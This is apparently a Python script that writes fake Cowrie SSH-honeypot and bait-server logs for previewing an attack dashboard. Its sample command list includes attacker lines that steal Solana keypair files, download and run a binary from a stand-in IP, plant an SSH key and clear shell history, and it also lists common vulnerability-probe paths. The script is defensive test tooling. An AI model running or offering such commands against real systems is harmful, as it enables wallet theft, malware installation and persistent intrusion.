#!/usr/bin/env python3
"""Generates FAKE attack data so you can preview/design the dashboard on your own PC.

  python3 demo_feed.py demo --hours-ago 5     # pretend we started 5h ago, then keep streaming
  python3 dashboard.py --base demo            # open http://localhost:8080
"""
import argparse
import json
import os
import random
import time
from datetime import datetime, timezone

PW = ["123456", "password", "admin", "root", "12345678", "123456789", "qwerty", "1234", "111111", "solana",
      "validator", "sol123", "P@ssw0rd", "toor", "raspberry", "ubuntu", "admin123", "1qaz2wsx", ""]
USERS = ["root"] * 8 + ["admin", "ubuntu", "sol", "solana", "validator", "user", "test", "pi", "oracle"]
CMDS = ["uname -a", "cat /proc/cpuinfo | grep name | wc -l", "nproc", "ls ~/.config/solana",
        "cat ~/.config/solana/id.json", "find / -name '*keypair*.json' 2>/dev/null", "free -m",
        "cd /tmp && wget http://203.0.113.9/x86_64 && chmod +x x86_64 && ./x86_64", "crontab -l",
        "echo 'ssh-rsa AAAA... ' >> ~/.ssh/authorized_keys", "solana-keygen pubkey", "w", "history -c"]
PATHS = ["/.env", "/wp-login.php", "/.git/config", "/cgi-bin/luci/;stok=/locale", "/phpmyadmin/", "/boaform/admin/formLogin",
         "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "/actuator/env", "/", "/config.json", "/solana/id.json"]
RPC = ["getHealth", "getVersion", "getIdentity", "getSlot", "getBalance", "getEpochInfo", "getVoteAccounts", "getClusterNodes"]
IPS = [f"{a}.{b}.{c}.{d}" for a, b, c, d in [(random.choice([1, 5, 14, 36, 45, 58, 61, 77, 91, 103, 112, 118, 159, 185, 194, 218]),
       random.randint(0, 255), random.randint(0, 255), random.randint(1, 254)) for _ in range(400)]]


CCS = ["CN"]*6+["US"]*4+["RU"]*3+["IN","BR","VN","DE","NL","KR","ID","SG","FR","GB","TW","IR","HK","UA","RO"]
IP_CC = {ip: random.choice(CCS) for ip in IPS}


def ts(t):
    return datetime.fromtimestamp(t, timezone.utc).isoformat().replace("+00:00", "Z")


def events(t):
    ip = random.choice(IPS)
    r = random.random()
    if r < 0.62:
        u, p = random.choice(USERS), random.choice(PW)
        ok = p in ("123456", "password", "root", "admin", "solana") and random.random() < .5
        return [("cowrie", {"eventid": "cowrie.session.connect", "src_ip": ip}),
                ("cowrie", {"eventid": "cowrie.login.success" if ok else "cowrie.login.failed", "src_ip": ip, "username": u, "password": p})]
    if r < 0.75:
        return [("cowrie", {"eventid": "cowrie.command.input", "src_ip": ip, "input": random.choice(CMDS)})]
    if r < 0.87:
        return [("bait", {"eventid": "bait.web", "src_ip": ip, "method": "GET", "path": random.choice(PATHS)})]
    if r < 0.985:
        return [("bait", {"eventid": "bait.solana_rpc", "src_ip": ip, "method": random.choice(RPC)})]
    return [("cowrie", {"eventid": "cowrie.session.file_download", "src_ip": ip, "url": "http://203.0.113.9/x86_64",
                        "shasum": "%064x" % random.getrandbits(256)})]


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("base")
    ap.add_argument("--hours-ago", type=float, default=3)
    ap.add_argument("--once", action="store_true", help="write history only, don't keep streaming")
    a = ap.parse_args()
    for d in ("log", "bait-log"):
        os.makedirs(os.path.join(a.base, d), exist_ok=True)
    start = time.time() - a.hours_ago * 3600
    open(os.path.join(a.base, "START_TIME"), "w").write(ts(start))
    files = {"cowrie": open(os.path.join(a.base, "log", "cowrie.json"), "w"),
             "bait": open(os.path.join(a.base, "bait-log", "bait.json"), "w")}

    def emit(t):
        for kind, ev in events(t):
            ev["timestamp"] = ts(t)
            ev["demo_cc"] = IP_CC.get(ev["src_ip"], "US")
            files[kind].write(json.dumps(ev) + "\n")

    t = start + 47  # first bot arrives 47s in
    while t < time.time():
        emit(t)
        t += random.expovariate(1 / 4)
    for f in files.values():
        f.flush()
    if a.once:
        return
    print("streaming fake events… Ctrl+C to stop")
    while True:
        time.sleep(random.expovariate(1 / 1.2))
        emit(time.time())
        for f in files.values():
            f.flush()


if __name__ == "__main__":
    main()
